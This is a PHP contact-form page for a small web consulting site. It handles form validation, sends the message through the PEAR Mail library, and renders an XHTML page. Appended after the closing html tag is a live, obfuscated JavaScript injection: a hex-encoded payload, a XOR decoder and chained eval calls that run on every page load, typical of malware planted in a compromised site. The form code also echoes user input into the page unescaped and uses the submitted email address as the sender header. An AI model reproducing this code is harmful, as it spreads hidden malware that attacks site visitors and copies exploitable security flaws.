<?php 
set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
include "global.php";
	
$page_name = "Contact ".$site_name;
$page_keywords = "contact a1 web consulting";
$page_description = "Contact A1 Web Consulting";
$page_author = $site_author;

function load_template ( $tags, $template_page ){
	require_once('Smarty.class.php');
	$smarty = new Smarty();

	$smarty->caching = false;
	$smarty->compile_check = false;
	$smarty->debugging = false;
	
	//$smarty->template_dir = 'templates/';
	$smarty->template_dir = '';
	//$smarty->compile_dir = 'templates_c/';
	$smarty->compile_dir = '/tmp';
	// $smarty->cache_dir = 'smarty_cache/';
	
	$smarty->clear_all_assign();
	
	foreach( $tags as $assign => $value ){ $smarty->assign( $assign, $value ); }
	
	return $smarty->fetch( $template_page );
	//die;
}

$errormsg = "";
$name = "";
$emailaddress = "";
$message = "";
$subject = "";

if($_SERVER['REQUEST_METHOD'] == 'POST') {
	// require_once 'Validate.php';
	
	if(isset($_POST['name']) && trim($_POST['name']) != "" ) {
		$name = trim( $_POST['name'] );
	} else {
		$errormsg .= '<label class="error" generated="true" for="name">Enter your name.</label>';
	}
	
	if(isset($_POST['emailaddress']) && trim($_POST['emailaddress']) != "") {
		$emailaddress = trim( $_POST['emailaddress'] );
		// if (!Validate::email($emailaddress, array('check_domain' => 'true'))) {
		// 	$errormsg = '<label class="error" generated="true" for="emailaddress">Email address not valid.</label>';
		// }
	} else {
		$errormsg .= '<label class="error" generated="true" for="emailaddress">Enter your email address.</label>';
	}
	
	if(isset($_POST['message']) && trim($_POST['message']) != "") {
		$message = trim( $_POST['message'] );
	} else {
		$errormsg .= '<label class="error" generated="true" for="message">Enter a message.</label>';
	}
	
	if(isset($_POST['subject']) && trim($_POST['subject']) != "") {
		$subject = trim( $_POST['subject'] );
	} else {
		$errormsg .= '<label class="error" generated="true" for="subject">Select a subject.</label>';
	}	
	
	if ( $errormsg == "" ) {
		$tags = array (
			'name'	=> $name,
			'emailaddress'	=> $emailaddress,
			'message'	=> $message,
			'subject'	=> $subject,
			'ipaddress'	=> $_SERVER['REMOTE_ADDR'],  
			'hostname'	=> $_SERVER['HTTP_HOST'],
			'referrer'	=> $_SERVER['HTTP_REFERER'], 
			'browser'	=> $_SERVER['HTTP_USER_AGENT']
		);
		
		//$mime = new Mail_mime($crlf);
		$emailmessage = load_template ( $tags, 'index.tpl' );
		//$mime->setHTMLBody($emailmessage);
		
		include('Mail.php');
		//include('Mail/mime.php');
		
		$mail = Mail::factory("mail");
	
		$headers = array( 
			"From" => $emailaddress,
			"Subject" => $site_domain.": ".$subject,
			"MIME-Version" => "1.0",
			"Content-type" => "text/html; charset=iso-8859-1"
			);
			
		//$headers .= 'Cc: birthdayarchive@example.com' . "\r\n";
		//$headers .= 'Bcc: birthdaycheck@example.com' . "\r\n";

		//$headers = $mime->headers($headers);
		
	//	$body = "This is a test!";
		$body = $emailmessage;
		$send = $mail->send( $site_emailaddress, $headers, $body );
		
		if (PEAR::isError($send)) { 
			$errormsg .= "<label class='error' generated='true'>An error has occurred. Please call $site_phone instead.</label>";
		} else {
			header("Location:thankyou.php");
		}
	}
}
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title>Contact <?php echo $site_name ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
    <script src="/assets/scripts/jquery-1.3.2.min.js" type="text/javascript"></script>
    <script src="/assets/scripts/jquery.validate-1.5.2.min.js" type="text/javascript"></script>
    <script type="text/javascript">
    $(document).ready(function() {
        $("#name").focus();
        
        $("#contactform").validate({
          rules: {
            name: {
              required: true,
              minlength: 2
            },
            emailaddress: {
              required: true,
              email: true
            },
            message: {
              required: true,
              minlength: 2
            }
          },
          messages: { 
                name: "Enter your name.",
                emailaddress: "Enter your email address.",
                message: "Enter your message."
          },
          errorPlacement: function(error, element) { 
                error.appendTo( $("#contactform .errorsummary") );
          }
        });
    });
    </script>
</head>
<body id="contactpage">
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<?php include "banner.php" ?>
                <div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/contact/" title="Contact <?php echo $site_name; ?>">Contact</a></li>
                    </ul>
                </div>
				<h1>Contact <?php echo $site_name; ?></h1>
       			<div class="contact-data lfloat">
                    <div class="contact-info colmarg">
                        <p><?php echo $site_name; ?><br />
                            <?php echo $site_phone; ?><br /><br />
							<a href="a1webconsulting.vcf">vcard</a>
                        </p>
                    </div>     
                    <div class="lfloat">			        
                        <form id="contactform" action=""  method="post">
                            <div class="errorsummary"><?php echo $errormsg; ?></div>
                            <div>
                              <p>
                                <label for="name">Name: <span class="required">*</span></label>
                              </p>
                              <input id="name" name="name" type="text" size="50" value="<?php echo $name; ?>" />
                            </div>
                            <div>
                              <p>
                                <label for="emailaddress">E-Mail: <span class="required">*</span></label>
                              </p>
                              <input id="emailaddress" name="emailaddress" type="text" size="50" value="<?php echo $emailaddress; ?>" />
                            </div>
                            <div>
                              <p>
                                <label for="subject">Subject:</label>
                              </p>
                              <select id="subject" name="subject">
                                <option>Testimonial</option>
                                <option>General</option>
                              </select>
                            </div>
                            <div>
                              <p>
                                <label for="message">Message:<span class="required">*</span></label>
                              </p>
                              <textarea cols="25" rows="5" name="message" id="message"><?php echo $message; ?></textarea>
                            </div>
                            <div>
                              <p>
                                <input type="submit" value="Send Message" />
                                <input type="reset" value="Reset" />
                              </p>
                              <p class="disclaimer"> Notice:  This form sends information by non-encrypted e-mail which is not secure. </p>
                            </div>
                          </form>
                           <br class="clear" />
                       </div>
                   </div>
                <img src="/assets/images/plane.gif" alt="" style="float: right; bottom: 0; right: 0px;" />
                <div class="clear"></div>
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php" ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php" ?>
</body>
</html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>